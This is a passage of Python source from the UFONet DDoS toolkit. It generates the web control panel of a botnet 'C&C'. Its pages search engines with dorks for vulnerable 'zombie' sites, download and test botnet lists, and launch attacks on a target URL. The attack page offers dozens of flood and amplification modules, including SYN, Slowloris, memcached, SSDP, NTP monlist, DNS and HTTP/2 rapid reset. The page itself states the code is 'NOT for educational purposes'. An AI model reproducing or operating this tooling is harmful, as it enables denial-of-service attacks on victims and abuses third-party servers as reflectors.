            <li><a href="javascript:alert('The truth being enveloped by obscure things...');"><span></span>'obscuris vera involvens'</a></li>
            <li><a href="javascript:alert('Everything changes, nothing perishes...');"><span></span>'omnia mutantur, nihil interit'</a></li>
            <li><a href="javascript:alert('One world...');"><span></span>'orbis unum'</a></li>
            <li><a href="javascript:alert('If you want peace, prepare the war...');"><span></span>'si vis pacem, para bellum'</a></li>
            <li><a href="javascript:alert('Man is a wolf to man...');"><span></span>'homo homini lupus'</a></li>
            <li><a href="javascript:alert('Ignorance is the cause of fear...');"><span></span>'causa de timendi est nescire'</a></li>
            <li><a href="javascript:alert('There is still time...');"><span></span>'adhuc tempus'</a></li>
            <li><a href="javascript:alert('No regime is sustained for a long time exercising violence...');"><span></span>'iniqua nunquam regna perpetuo manent'</a></li>
            <li><a href="javascript:alert('From one, learn all...');"><span></span>'ab uno disce omnes'</a></li>
            <li><a href="javascript:alert('One for all, all for one...');"><span></span>'unus pro omnibus, omnes pro uno'</a></li>
            <li><a href="javascript:alert('Do what you are doing...');"><span></span>'age quod agis'</a></li>
            <li><a href="javascript:alert('Make your move...');"><span></span>'fac et excusa'</a></li>
            <li><a href="javascript:alert('Divide and conquer...');"><span></span>'divide et impera'</a></li>
            <li><a href="javascript:alert('If you did it, deny it...');"><span></span>'si fecisti nega'</a></li>
            <li><a href="javascript:alert('There is no law, if there is a need...');"><span></span>'necessitas caret lege'</a></li>
            <li><a href="javascript:alert('Let justice be done, and let the world perish...');"><span></span>'fiat iustitia, et pereat mundus'</a></li>
        </ul>
    </div>
</td>
<td><img src='data:image/png;base64,"""+self.ufonet_logo_img+"""'></td><td>
</td></tr></table><br>
<br /><b><a href="https://ufonet.03c8.net" target="_blank">UFONet</a></b> - is a /disruptive_toolkit/ that allows to perform <a href="https://en.wikipedia.org/wiki/Distributed_denial-of-service" target="_blank">DDoS</a> and <a href="https://en.wikipedia.org/wiki/Denial-of-service_attack" target="_blank">DoS</a> attacks ...<br /><br /><font color="yellow">w3ap0n1z1ng l33t/h4ckt1v1sts/cr4ck3rs/sK1ds...<br />&nbsp;&nbsp;4 pWn1ng c0rrupt$/g0vs/evilC0rps...<br />&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;8======D&nbsp;&nbsp;<font color="red">$1nce: <b>2013</b></font> &lt;-</font><br /><br />
<div id="tt">REMEMBER -> This code is NOT for educational purposes!</div><br />
<script type="text/javascript">
startTyping(text, 80, "tt");
</script><br />
<button title="Start Mothership..." onclick="Start()" style="color:yellow; height:40px; width:240px; font-weight:bold; background-color:red; border: 2px solid yellow;">START MOTHERSHIP!</button>""" + self.pages["/footer"]

        self.pages["/gui"] = self.pages["/header"] + """<script>function News() {
        var win_requests = window.open("news","_blank","fullscreen=no, scrollbars=1, titlebar=no, toolbar=no, location=no, status=no, menubar=no, top=190, left=360, width=860, height=480, resizable=yes", false);
      }
function Missions() {
        var win_requests = window.open("missions","_blank","fullscreen=yes, scrollbars=1, titlebar=no, toolbar=no, location=no, status=no, menubar=no, top=190, left=360, width=860, height=480, resizable=yes", false);
      }
function Stats() {
        var win_requests = window.open("stats","_blank","fullscreen=yes, scrollbars=1, titlebar=no, toolbar=no, location=no, status=no, menubar=no, top=190, left=360, width=860, height=480, resizable=yes", false);
      }
function Browser() {
        var win_requests = window.open("browser","_blank","fullscreen=yes, scrollbars=1, titlebar=no, toolbar=no, location=no, status=no, menubar=no, top=190, left=360, width=860, height=480, resizable=yes", false);
      }
function Board() {
        var win_requests = window.open("board","_blank","fullscreen=yes, scrollbars=1, titlebar=no, toolbar=no, location=no, status=no, menubar=no, top=190, left=360, width=860, height=480, resizable=yes", false);
      }
function Links() {
        var win_requests = window.open("links","_blank","fullscreen=yes, scrollbars=1, titlebar=no, toolbar=no, location=no, status=no, menubar=no, top=190, left=360, width=860, height=480, resizable=yes", false);
      }
function Streams() {
        var win_requests = window.open("streams","_blank","fullscreen=yes, scrollbars=1, titlebar=no, toolbar=no, location=no, status=no, menubar=no, top=190, left=360, width=860, height=480, resizable=yes", false);
      }
function TV() {
        var win_requests = window.open("tv","_blank","fullscreen=yes, scrollbars=1, titlebar=no, toolbar=no, location=no, status=no, menubar=no, top=190, left=360, width=860, height=480, resizable=yes", false);
      }
function Grid() {
        var win_requests = window.open("grid","_blank","fullscreen=yes, scrollbars=1, titlebar=yes, top=180, left=320, width=720, height=460, resizable=yes", false);
      }
function Wargames() {
        var win_requests = window.open("wargames","_blank","fullscreen=yes, scrollbars=1, titlebar=yes, top=180, left=320, width=720, height=460, resizable=yes", false);
      }
</script>
</head>
<body bgcolor="black" text="yellow" style="font-family:Â Courier, 'Courier New', monospace;" onload="start()" onresize="resize()" onorientationchange="resize()" onmousedown="context.fillStyle='rgba(0,0,0,'+opacity+')'" onmouseup="context.fillStyle='rgb(0,0,0)'">
<canvas id="starfield" style="z-index:-1; background-color:#000000; position:fixed; top:0; left:0;"></canvas>
<center>
<table cellpadding="38" cellspacing="38">
<tr>
 <td>
<div class="ringMenu">
<ul>
  <li class="main"><a target="_blank" href="wormhole">Wormhole</a></li>
  <li class="top"><a href="botnet">Botnet</a></li>
  <li class="right"><a href="explore">Explore</a></li>
  <li class="bottom"><a href="attack">Attack</a></li>
  <li class="left"><a href="globalnet">Globalnet</a></li>
</ul>
</div>
 </td>
 <td>
<table border="1" bgcolor="black" cellpadding="24" cellspacing="25">
<tr>
<td>
<pre>Welcome to: <a href="https://ufonet.03c8.net/" target="_blank">UFONet</a> [ <b>C&C/DarkNET</b> ] 

------------------------------------

| <a href="/help" target="_blank">HELP</a> - <a href="/faq" target="_blank">F.A.Q.</a> | <a href="/shop" target="_blank">SHOP!</a> | <a href="/author" target="_blank">AUTHOR</a>

------------------------------------<b>
""" + self.options.version + """</b> 
 - Rel: """ + self.release_date + """ - Dep: """ + time.ctime(os.path.getctime('ufonet')) + """ 

| <a href='javascript:runCommandX("cmd_view_changelog")'>LOG</a> | <a href="https://code.03c8.net/epsylon/ufonet" target="_blank">C0DE</a> - <a href="https://github.com/epsylon/ufonet" target="_blank">MIRROR</a> - <a href='"""+torrent_seed+"""' target="_blank">SEED</a> | <a href='javascript:runCommandX("cmd_check_tool")'>UPDATE!</a> |

-------------------------------------

Mothership ID: <b>""" + str(self.mothership_id) + """</b>
 - Stats: <a href="/stats" target="_blank"><b>""" + str(self.mothership_model) + """</b></a>
 - Ranking: <a href="/ranking" target="_blank"><b>""" + str(self.ranking) + """</b></a><br>
 - Proxy: <a href='javascript:runCommandX("cmd_check_tor")'><b>CHECK-TOR!</b></a><br>
 - Chargo: <a href='javascript:runCommandX("cmd_list_army")'><b>"""+ self.total_botnet +"""</b></a><br>
 - Nodes: <a href='javascript:runCommandX("cmd_list_nodes")'><b>"""+str(len(self.list_globalnet)+len(self.list_blackholes))+"""</b></a><br>
"""+str(self.current_tasks)+"""</td>
<td>
 <table>
 <tr>
  <td>
  <table cellpadding="2" cellspacing="5">
    <tr>
<td align="right"><img src='data:image/png;base64,"""+self.alien13_img+"""' onclick="Browser()"><br><a href="javascript:Browser()">SHIP.BROWSER</a></td><td align="right"><img src='data:image/png;base64,"""+self.alien1_img+"""' onclick="News()"><br><a href="javascript:News()">SHIP.NEWS</a></td><td align="right"><img src='data:image/png;base64,"""+self.alien2_img+"""' onclick="Missions()"><br><a href="javascript:Missions()">SHIP.MISSIONS</a></td></tr><tr><td align="right"><img src='data:image/png;base64,"""+self.alien5_img+"""' onclick="TV()"><br><a href="javascript:TV()">SHIP.TV</a></td><td align="right"><img src='data:image/png;base64,"""+self.alien10_img+"""' onclick="Links()"><br><a href="javascript:Links()">GLOBAL.LINKS</a></td><td align="right"><img src='data:image/png;base64,"""+self.alien9_img+"""' onclick="Streams()"><br><a href="javascript:Streams()">GLOBAL.STREAMS</a></td></tr><tr><td align="right"><img src='data:image/png;base64,"""+self.alien4_img+"""' onclick="Board()"><br><a href="javascript:Board()">GLOBAL.BOARD</a></td><td align="right"><img src='data:image/png;base64,"""+self.alien6_img+"""' onclick="Grid()"><br><a href="javascript:Grid()">GLOBAL.GRID</a></td><td align="right"><img src='data:image/png;base64,"""+self.alien8_img+"""' onclick="Wargames()"><br><a href="javascript:Wargames()">GLOBAL.WARGAMES</a>
</td></tr></table>
 </tr>
 </table>
 </td>
</tr>
</table>
</td>
</tr>
</table><center><br><br>
<div id="cmdOut"></div>
""" + self.pages["/footer"]

        self.pages["/botnet"] = self.pages["/header"] + """<script language="javascript"> 
function Requests() {
        var win_requests = window.open("requests","_blank","fullscreen=no, titlebar=yes, top=180, left=320, width=720, height=460, resizable=yes", false);
      }
function Maps() {
        var win_map = window.open("cmd_view_army","_blank","fullscreen=yes, resizable=yes", false);
        win_map.resizeTo(screen.width,screen.height);
      }
function Start(){
        dork=document.getElementById("dork").value
        s_engine = document.getElementById('engines_list').options[document.getElementById('engines_list').selectedIndex].text;
        if (document.getElementById("autosearch").checked){
        document.getElementById("autosearch").value = "on";
        } else {
        document.getElementById("autosearch").value = "off";
        }
        autosearch = document.getElementById("autosearch").value
        if (document.getElementById("dork_list").checked){
        document.getElementById("dork_list").value = "on";
        } else {
        document.getElementById("dork_list").value = "off";
        }
        dork_list = document.getElementById("dork_list").value
        if(dork == "" && dork_list == "off" && autosearch == "off") {
          window.alert("You need to enter a source for dorking...");
          return
         }else{
          exclude_engines=document.getElementById("exclude_engines").value
          if (document.getElementById("all_engines").checked){
          document.getElementById("all_engines").value = "on";
          } else {
          document.getElementById("all_engines").value = "off";
          }
          all_engines = document.getElementById("all_engines").value
          params="autosearch="+escape(autosearch)+"&dork="+escape(dork)+"&dork_list="+escape(dork_list)+"&s_engine="+escape(s_engine)+"&all_engines="+escape(all_engines)+"&exclude_engines="+escape(exclude_engines)
        runCommandX("cmd_search",params)      
         }
      }
function Download_Botnet_IP(){
        blackhole=document.getElementById("download_botnet_ip").value
        params="blackhole="+escape(blackhole)
        runCommandX("cmd_download_botnet_ip",params)      
         }
function showHide() 
     {
        if(document.getElementById("dork_list").checked) 
        {
         document.getElementById("dork_pattern").style.display = "none";
         document.getElementById("autosearch_pattern").style.display = "none";
        } 
        else {
         document.getElementById("dork_pattern").style.display = "";
         document.getElementById("autosearch_pattern").style.display = "";
        }
     }
function showHideEngines()
     {
        if(document.getElementById("all_engines").checked)
        {
         document.getElementById("s_engine").style.display = "none";
         document.getElementById("sex_engine").style.display = "";
        }
        else {
         document.getElementById("s_engine").style.display = "";
         document.getElementById("sex_engine").style.display = "none";
        }
     }
function HideAll() 
     {
        if(document.getElementById("autosearch").checked) 
        {
         document.getElementById("s_engine").style.display = "none";
         document.getElementById("dork_pattern").style.display = "none";
         document.getElementById("list_pattern").style.display = "none";
         document.getElementById("allengines_pattern").style.display = "none";
         document.getElementById("all_engines").checked = false;
         document.getElementById("dork_list").checked = false;
         document.getElementById("dork").value = "";
        } 
        else {
         document.getElementById("s_engine").style.display = "";
         document.getElementById("dork_pattern").style.display = "";
         document.getElementById("list_pattern").style.display = "";
         document.getElementById("allengines_pattern").style.display = "";
        }
     }
</script>
</head>
<body bgcolor="black" text="yellow" style="font-family:Â Courier, 'Courier New', monospace;" onload="start()" onresize="resize()" onorientationchange="resize()" onmousedown="context.fillStyle='rgba(0,0,0,'+opacity+')'" onmouseup="context.fillStyle='rgb(0,0,0)'">
<canvas id="starfield" style="z-index:-1; background-color:#000000; position:fixed; top:0; left:0;"></canvas>
<center>
<table cellpadding="38" cellspacing="38">
<tr>
 <td>
<div class="ringMenu">
<ul>
  <li class="main"><a href="botnet">Botnet</a></li>
  <li class="top"><a href="globalnet">Globalnet</a></li>
  <li class="right"><a href="explore">Explore</a></li>
  <li class="bottom"><a href="attack">Attack</a></li>
  <li class="left"><a href="gui">RETURN</a></li>
</ul>
</div>
 </td>
 <td>
<table bgcolor="black" cellpadding="24" cellspacing="25" border="1">
<tr><td>
<pre>
 <button title="Configure how you will perform requests (proxy, HTTP headers, etc)..." onclick="Requests()">Configure requests</button>
<form method='GET'><br><hr><br>Search Botnet:<br><div id="autosearch_pattern" style="display:block;">  
  * Search automatically (may take time!) <input type="checkbox" CHECKED id="autosearch" onchange="HideAll()"></div><div id="dork_pattern" style="display:none;">  
  * Search using a dork: <input type="text" name="dork" id="dork" size="20" placeholder="page.php?url="></div><div id="list_pattern" style="display:none;">  
  * Search using a list (from: botnet/dorks.txt): <input type="checkbox" id="dork_list" onchange="showHide()"></div><div id="s_engine" name="s_engine" style="display:none;">  
  * Search using this search engine: <select id="engines_list">
  <option value="duck" selected>duck</option>
  <option value="bing">bing</option>
  <option value="brave">brave</option>
  <option value="mojeek">mojeek</option>
  <option value="yahoo">yahoo</option>
  <option value="startpage">startpage</option>
  <option value="ecosia">ecosia</option>
  </select></div><div id="allengines_pattern" style="display:none;">
  * Search using all search engines: <input type="checkbox" name="all_engines" id="all_engines" onchange="showHideEngines()"></div><div id="sex_engine" name="sex_engine" style="display:none;">
  * Exclude this search engines: <input type="text" name="exclude_engines" id="exclude_engines" size="10" placeholder="Yahoo,Bing"></div></form>
  <button title="Start to search for zombies..." style="color:yellow; height:40px; width:240px; font-weight:bold; background-color:red; border: 2px solid yellow;" onClick=Start()>SEARCH!</button>
<br><hr>
<br>Download Botnet: <center><br><a href='javascript:runCommandX("cmd_list_nodes")'>LIST NODES</a> | <a href='javascript:runCommandX("cmd_download_nodes")'>TAKE ALL!</a> | <input type="text" name="download_botnet_ip" id="download_botnet_ip" size="20" value=''> <button title="Start to search for zombies..." style="color:yellow; height:40px; width:140px; font-weight:bold; background-color:red; border: 2px solid yellow;" onClick=Download_Botnet_IP()>TAKE IT!</button></center>
<hr>
Test Botnet: <center><br><a href='javascript:runCommandX("cmd_test_offline")'>Offline</a> | <a href='javascript:runCommandX("cmd_test_all")'>ALL</a> | <a href='javascript:runCommandX("cmd_test_army")'>Zombies</a> | <a href='javascript:runCommandX("cmd_test_rpcs")'>XML-RPCs</a> | <a href='javascript:runCommandX("cmd_attack_me")'>Attack Me!</a></center>
<hr>
View Botnet: <button title="Build a map and geo-deploy your botnet on it..." onclick="Maps()">Generate map!</button></pre>
</td>
<td>
<table cellpadding="5" cellspacing="2">
<tr>
<td align="right">Total Botnet = <b><a href='javascript:runCommandX("cmd_list_army")'><font size='5'>"""+ self.total_botnet +"""</font></a></b></td>
</tr>
<tr><td><hr></td></tr>
<tr><td><table align="right"><tr><td>Zombies:</td><td><a href='javascript:runCommandX("cmd_list_zombies")'>"""+self.num_zombies+"""</a></td></tr></table></td></tr>
<tr><td><table align="right"><tr><td>Aliens:</td><td><a href='javascript:runCommandX("cmd_list_aliens")'>"""+self.num_aliens+"""</a></td></tr></table></td></tr>
<tr><td><table align="right"><tr><td>Droids:</td><td><a href='javascript:runCommandX("cmd_list_droids")'>"""+self.num_droids+"""</a></td></tr></table></td></tr>
<tr><td><table align="right"><tr><td>UCAVs:</td><td><a href='javascript:runCommandX("cmd_list_ucavs")'>"""+self.num_ucavs+"""</a></td></tr></table></td></tr>
<tr><td><table align="right"><tr><td>XML-RPCs:</td><td><a href='javascript:runCommandX("cmd_list_rpcs")'>"""+self.num_rpcs+"""</a></td></tr></table></td></tr>
<tr><td><table align="right"><tr><td>NTPs:</td><td><a href='javascript:runCommandX("cmd_list_ntps")'>"""+self.num_ntps+"""</a></td></tr></table></td></tr>
<tr><td><table align="right"><tr><td>DNSs:</td><td><a href='javascript:runCommandX("cmd_list_dnss")'>"""+self.num_dnss+"""</a></td></tr></table></td></tr>
<tr><td><table align="right"><tr><td>SNMPs:</td><td><a href='javascript:runCommandX("cmd_list_snmps")'>"""+self.num_snmps+"""</a></td></tr></table></td></tr>
<tr><td><hr></td></tr>
<tr>
<td align="right">GLOBAL.RADAR (nodes) = <b><font size='5' align="right"><a href="/radar" target="_blank">"""+str(len(self.list_globalnet))+"""</a></font></b></td>
</tr>
<tr>
<td align="right">SHIP.WARPS (nodes) = <b><font size='5' align="right"><a href="/blackholes" target="_blank">"""+str(len(self.list_blackholes))+"""</a></font></b></td>
</tr>
</table>
</table>
</td>
</tr></table>
<hr>
<div id="cmdOut"></div>
""" + self.pages["/footer"]

        self.pages["/attack"] = self.pages["/header"] + """<script language="javascript"> 
function Requests() {
        var win_requests = window.open("requests","_blank","fullscreen=no, titlebar=yes, top=180, left=320, width=720, height=460, resizable=yes", false);
      }
function DisableEmptyMods() {
        var _x = new XMLHttpRequest();
        _x.open("GET", "/cmd_mods_status", true);
        _x.onreadystatechange = function(){
            if(_x.readyState==4 && _x.status==200){
                var parts = _x.responseText.split(" ");
                for(var i=0;i<parts.length;i++){
                    var kv = parts[i].split("=");
                    if(kv.length!==2) continue;
                    var name = kv[0], n = parseInt(kv[1],10);
                    var el = document.getElementById(name);
                    if(!el) continue;
                    if(n>0){
                        el.disabled = false;
                        el.title = "Reflectors available: "+n;
                        el.style.background = "";
                        el.style.color = "";
                    } else {
                        el.disabled = true;
                        el.value = "";
                        el.title = "No real reflectors in botnet/"+(name=="tachyon"?"dns":(name=="monlist"?"ntp":(name=="sniper"?"snmp":name)))+".txt -> populate first";
                        el.style.background = "#222";
                        el.style.color = "#666";
                        el.placeholder = "n/a";
                    }
                }
            }
        };
        _x.send();
      }
function ShowPanel() {
        if (document.getElementById("extra_attack").checked){
               document.getElementById("extra_panel").style.display = "block";
               DisableEmptyMods();
               document.getElementById("loic").value = "";
               document.getElementById("loris").value = "";
               document.getElementById("ufosyn").value = "";
               document.getElementById("spray").value = "";
               document.getElementById("smurf").value = "";
               document.getElementById("xmas").value = "";
               document.getElementById("nuke").value = "";
               document.getElementById("tachyon").value = "";
               document.getElementById("monlist").value = "";
               document.getElementById("fraggle").value = "";
               document.getElementById("sniper").value = "";
               document.getElementById("ufoack").value = "";
               document.getElementById("uforst").value = "";
               document.getElementById("droper").value = "";
               document.getElementById("overlap").value = "";
               document.getElementById("pinger").value = "";
               document.getElementById("ufoudp").value = "";
               document.getElementById("memcached").value = "";
               document.getElementById("chargen").value = "";
               document.getElementById("cldap").value = "";
               document.getElementById("ssdp").value = "";
               document.getElementById("qotd").value = "";
               document.getElementById("tftp").value = "";
               document.getElementById("wsdisco").value = "";
               document.getElementById("coap").value = "";
               document.getElementById("mssql").value = "";
               document.getElementById("arms").value = "";
               document.getElementById("plex").value = "";
               document.getElementById("netbios").value = "";
               document.getElementById("ripv1").value = "";
               document.getElementById("middlebox").value = "";
               document.getElementById("rapidreset").value = "";
               document.getElementById("slowread").value = "";
               document.getElementById("goldeneye").value = "";
               document.getElementById("finflood").value = "";
               document.getElementById("dbstress").value = "";
             } else {
               document.getElementById("extra_panel").style.display = "none";
               document.getElementById("loic").value = "";
               document.getElementById("loris").value = "";
               document.getElementById("ufosyn").value = "";
               document.getElementById("spray").value = "";
               document.getElementById("smurf").value = "";
               document.getElementById("xmas").value = "";
               document.getElementById("nuke").value = "";
               document.getElementById("tachyon").value = "";
               document.getElementById("monlist").value = "";
               document.getElementById("fraggle").value = "";
               document.getElementById("sniper").value = "";
               document.getElementById("ufoack").value = "";
               document.getElementById("uforst").value = "";
               document.getElementById("droper").value = "";
               document.getElementById("overlap").value = "";
               document.getElementById("pinger").value = "";
               document.getElementById("ufoudp").value = "";
               document.getElementById("memcached").value = "";
               document.getElementById("chargen").value = "";
               document.getElementById("cldap").value = "";
               document.getElementById("ssdp").value = "";
               document.getElementById("qotd").value = "";
               document.getElementById("tftp").value = "";
               document.getElementById("wsdisco").value = "";
               document.getElementById("coap").value = "";
               document.getElementById("mssql").value = "";
               document.getElementById("arms").value = "";
               document.getElementById("plex").value = "";
               document.getElementById("netbios").value = "";
               document.getElementById("ripv1").value = "";
               document.getElementById("middlebox").value = "";
               document.getElementById("rapidreset").value = "";
               document.getElementById("slowread").value = "";
               document.getElementById("goldeneye").value = "";
               document.getElementById("finflood").value = "";
               document.getElementById("dbstress").value = "";
             }
      }
function Maps() {
         var win_map = window.open("/cmd_view_attack?target="+target,"_blank","fullscreen=yes, resizable=yes", false);
         win_map.resizeTo(screen.width,screen.height);
      }
function ShowModOnly() {
        if (document.getElementById("mod_only").checked){
            if (!document.getElementById("extra_attack").checked){
                document.getElementById("extra_attack").checked = true;
                ShowPanel();
            }
        }
      }
function Start(){
        document.getElementById("attack_button").text = "STOP!"
        document.getElementById("attack_button").style = "color:red; height:40px; width:240px; font-weight:bold; background-color:yellow; border: 2px solid red;"
	target=document.getElementById("target").value
        String.prototype.startsWith = function(prefix){
        return this.indexOf(prefix) === 0;
        }
        if(target.startsWith("http")){
             path=document.getElementById("path").value
             rounds=document.getElementById("rounds").value
             dbstress=document.getElementById("dbstress").value
             loic=document.getElementById("loic").value
             loris=document.getElementById("loris").value
             ufosyn=document.getElementById("ufosyn").value
             spray=document.getElementById("spray").value
             smurf=document.getElementById("smurf").value
             xmas=document.getElementById("xmas").value
             nuke=document.getElementById("nuke").value
             tachyon=document.getElementById("tachyon").value
             monlist=document.getElementById("monlist").value
             fraggle=document.getElementById("fraggle").value
             sniper=document.getElementById("sniper").value
             ufoack=document.getElementById("ufoack").value
             uforst=document.getElementById("uforst").value
             droper=document.getElementById("droper").value
             overlap=document.getElementById("overlap").value
             pinger=document.getElementById("pinger").value
             ufoudp=document.getElementById("ufoudp").value
             memcached=document.getElementById("memcached").value
             chargen=document.getElementById("chargen").value
             cldap=document.getElementById("cldap").value
             ssdp=document.getElementById("ssdp").value
             qotd=document.getElementById("qotd").value
             tftp=document.getElementById("tftp").value
             wsdisco=document.getElementById("wsdisco").value
             coap=document.getElementById("coap").value
             mssql=document.getElementById("mssql").value
             arms=document.getElementById("arms").value
             plex=document.getElementById("plex").value
             netbios=document.getElementById("netbios").value
             ripv1=document.getElementById("ripv1").value
             middlebox=document.getElementById("middlebox").value
             rapidreset=document.getElementById("rapidreset").value
             slowread=document.getElementById("slowread").value
             goldeneye=document.getElementById("goldeneye").value
             finflood=document.getElementById("finflood").value
             mod_only=document.getElementById("mod_only").checked?"on":"off"
             if(ufosyn || spray || smurf || xmas || nuke || tachyon || monlist || fraggle || sniper || ufoack || uforst || droper || overlap || pinger || ufoudp || memcached || chargen || cldap || ssdp || qotd || tftp || wsdisco || coap || mssql || arms || plex || netbios || ripv1 || middlebox || rapidreset || slowread || finflood){ // root required!
               window.alert("You need 'root' access! A shell prompt will appear; enter your sudo password to continue.");
             }
             if(mod_only=="on" && !(loic || loris || ufosyn || spray || smurf || xmas || nuke || tachyon || monlist || fraggle || sniper || ufoack || uforst || droper || overlap || pinger || ufoudp || memcached || chargen || cldap || ssdp || qotd || tftp || wsdisco || coap || mssql || arms || plex || netbios || ripv1 || middlebox || rapidreset || slowread || goldeneye || finflood || dbstress)){
               window.alert("Mod-only mode requires at least one Extra(s) attack.");
               return
             }
             var _qs = "mod_only="+escape(mod_only)
                  +"&dbstress="+escape(dbstress)
                  +"&loic="+escape(loic)+"&loris="+escape(loris)+"&slowread="+escape(slowread)+"&goldeneye="+escape(goldeneye)+"&rapidreset="+escape(rapidreset)+"&finflood="+escape(finflood)
                  +"&ufosyn="+escape(ufosyn)+"&xmas="+escape(xmas)+"&nuke="+escape(nuke)+"&ufoack="+escape(ufoack)+"&uforst="+escape(uforst)+"&droper="+escape(droper)+"&overlap="+escape(overlap)+"&pinger="+escape(pinger)+"&ufoudp="+escape(ufoudp)
                  +"&spray="+escape(spray)+"&smurf="+escape(smurf)+"&fraggle="+escape(fraggle)+"&tachyon="+escape(tachyon)+"&monlist="+escape(monlist)+"&sniper="+escape(sniper)
                  +"&memcached="+escape(memcached)+"&chargen="+escape(chargen)+"&cldap="+escape(cldap)+"&ssdp="+escape(ssdp)+"&qotd="+escape(qotd)+"&tftp="+escape(tftp)+"&wsdisco="+escape(wsdisco)+"&coap="+escape(coap)+"&mssql="+escape(mssql)+"&arms="+escape(arms)+"&plex="+escape(plex)+"&netbios="+escape(netbios)+"&ripv1="+escape(ripv1)+"&middlebox="+escape(middlebox);
             var _check = new XMLHttpRequest();
             _check.open("GET", "/cmd_army_check?"+_qs, false);
             _check.send(null);
             if(_check.status==200 && _check.responseText.indexOf("err=")===0){
                window.alert("Pre-flight check FAILED:\\n\\n"+_check.responseText.substring(4)+"\\n\\nSearch via dorking (zombies / open redirects):\\n  ./ufonet -s 'page.php?url='\\n  ./ufonet --auto-search\\n\\nOr scan your authorized scope for amp reflectors (memcached UDP/11211, ssdp UDP/1900, etc.) and add the real IPs to the corresponding botnet/<mod>.txt files.\\n\\nMods that hit the target directly from your IP/network (LOIC, LORIS, SLOWREAD, GOLDENEYE, RAPIDRESET, UFOSYN, NUKE, XMAS, UFOACK, UFORST, DROPER, OVERLAP, PINGER, UFOUDP, FINFLOOD) do NOT need any botnet file.");
                return
             }
             params="path="+escape(path)+"&rounds="+escape(rounds)+"&target="+escape(target)+"&mod_only="+escape(mod_only)+"&dbstress="+escape(dbstress)+"&loic="+escape(loic)+"&loris="+escape(loris)+"&ufosyn="+escape(ufosyn)+"&spray="+escape(spray)+"&smurf="+escape(smurf)+"&xmas="+escape(xmas)+"&nuke="+escape(nuke)+"&tachyon="+escape(tachyon)+"&monlist="+escape(monlist)+"&fraggle="+escape(fraggle)+"&sniper="+escape(sniper)+"&ufoack="+escape(ufoack)+"&uforst="+escape(uforst)+"&droper="+escape(droper)+"&overlap="+escape(overlap)+"&pinger="+escape(pinger)+"&ufoudp="+escape(ufoudp)+"&memcached="+escape(memcached)+"&chargen="+escape(chargen)+"&cldap="+escape(cldap)+"&ssdp="+escape(ssdp)+"&qotd="+escape(qotd)+"&tftp="+escape(tftp)+"&wsdisco="+escape(wsdisco)+"&coap="+escape(coap)+"&mssql="+escape(mssql)+"&arms="+escape(arms)+"&plex="+escape(plex)+"&netbios="+escape(netbios)+"&ripv1="+escape(ripv1)+"&middlebox="+escape(middlebox)+"&rapidreset="+escape(rapidreset)+"&slowread="+escape(slowread)+"&goldeneye="+escape(goldeneye)+"&finflood="+escape(finflood)
             if (document.getElementById("visual_attack").checked){
                document.getElementById("visual_attack").value = "on";
             } else {
                document.getElementById("visual_attack").value = "off";
             }
        }else{
          window.alert("You need to enter a valid url: http(s)://target.com");
          return
        }
	if(document.getElementById("visual_attack").value=="on"){
	   Maps()
	}
	runCommandX("cmd_attack",params)
}
</script>
</head>
<body bgcolor="black" text="yellow" style="font-family:Â Courier, 'Courier New', monospace;" onload="start()" onresize="resize()" onorientationchange="resize()" onmousedown="context.fillStyle='rgba(0,0,0,'+opacity+')'" onmouseup="context.fillStyle='rgb(0,0,0)'">
<canvas id="starfield" style="z-index:-1; background-color:#000000; position:fixed; top:0; left:0;"></canvas>
<center>
<table cellpadding="38" cellspacing="38">
<tr>
 <td>
<div class="ringMenu">
<ul>
  <li class="main"><a href="attack">Attack</a></li>
  <li class="top"><a href="globalnet">Globalnet</a></li>
  <li class="right"><a href="botnet">Botnet</a></li>
  <li class="bottom"><a href="explore">Explore</a></li>
  <li class="left"><a href="gui">RETURN</a></li>
</ul>
</div>
 </td>
 <td>
<table bgcolor="black" cellpadding="24" cellspacing="25" border="1">
<tr><td>
<pre>
  Set your target:     <input type="text" name="target" id="target" size="30" placeholder="http(s)://" required pattern="https?://.+"> <input type="checkbox" name="mod_only" id="mod_only" title="Mod-only (-m): launch Extra(s) without zombies / open-redirect" onclick='javascript:ShowModOnly();'> Mod-only

  Set place to attack: <input type="text" name="path" id="path" size="30" placeholder="/path/big.jpg">

  Number of rounds:    <input type="text" name="rounds" id="rounds" size="5" value="1">

<hr>
  <button title="Configure how you will perform requests (proxy, HTTP headers, etc)..." onclick="Requests()">Configure requests</button> | <input type="checkbox" name="visual_attack" id="visual_attack"> Generate map! | <input type="checkbox" name="extra_attack" id="extra_attack" onclick='javascript:ShowPanel();'> Extra(s)

<hr><div id="extra_panel" style="display:none;">
<table bgcolor="black" cellpadding="4" cellspacing="5" border="1"><tr>
<td align="left"><a href="https://en.wikipedia.org/wiki/Low_Orbit_Ion_Cannon" target="_blank">LOIC</a>:</td><td align="right">   <input type="text" name="loic" id="loic" size="4" placeholder="100"></td>
<td align="left"><a href="https://en.wikipedia.org/wiki/Slowloris_(software)" target="_blank">LORIS</a>:</td><td align="right">  <input type="text" name="loris" id="loris" size="4" placeholder="101"></td>
<td align="left"><a href="https://en.wikipedia.org/wiki/SYN_flood" target="_blank">UFOSYN</a>:</td><td align="right"> <input type="text" name="ufosyn" id="ufosyn" size="4" placeholder="100"></td>
<td align="left"><a href="https://en.wikipedia.org/wiki/Fraggle_attack" target="_blank">FRAGGLE</a>:</td><td align="right"> <input type="text" name="fraggle" id="fraggle" size="4" placeholder="101"></td>
</tr><tr>
<td align="left"><a href="https://en.wikipedia.org/wiki/TCP_reset_attack" target="_blank">UFORST</a>:</td><td align="right"> <input type="text" name="uforst" id="uforst" size="4" placeholder="101"></td>
<td align="left"><a href="https://en.wikipedia.org/wiki/Denial-of-service_attack#Reflected_attack" target="_blank">SPRAY</a>:</td><td align="right">  <input type="text" name="spray" id="spray" size="4" placeholder="110"></td>
<td align="left"><a href="https://en.wikipedia.org/wiki/Smurf_attack" target="_blank">SMURF</a>:</td><td align="right">  <input type="text" name="smurf" id="smurf" size="4" placeholder="100"></td>
<td align="left"><a href="https://en.wikipedia.org/wiki/Christmas_tree_packet" target="_blank">XMAS</a>:</td><td align="right">   <input type="text" name="xmas" id="xmas" size="4" placeholder="111"></td>
</tr><tr>
<td align="left"><a href="https://en.wikipedia.org/wiki/IP_fragmentation_attack" target="_blank">DROPER</a>:</td><td align="right">   <input type="text" name="droper" id="droper" size="4" placeholder="101"></td>
<td align="left"><a href="https://en.wikipedia.org/wiki/Simple_Network_Management_Protocol" target="_blank">SNIPER</a>:</td><td align="right">   <input type="text" name="sniper" id="sniper" size="4" placeholder="100"></td>
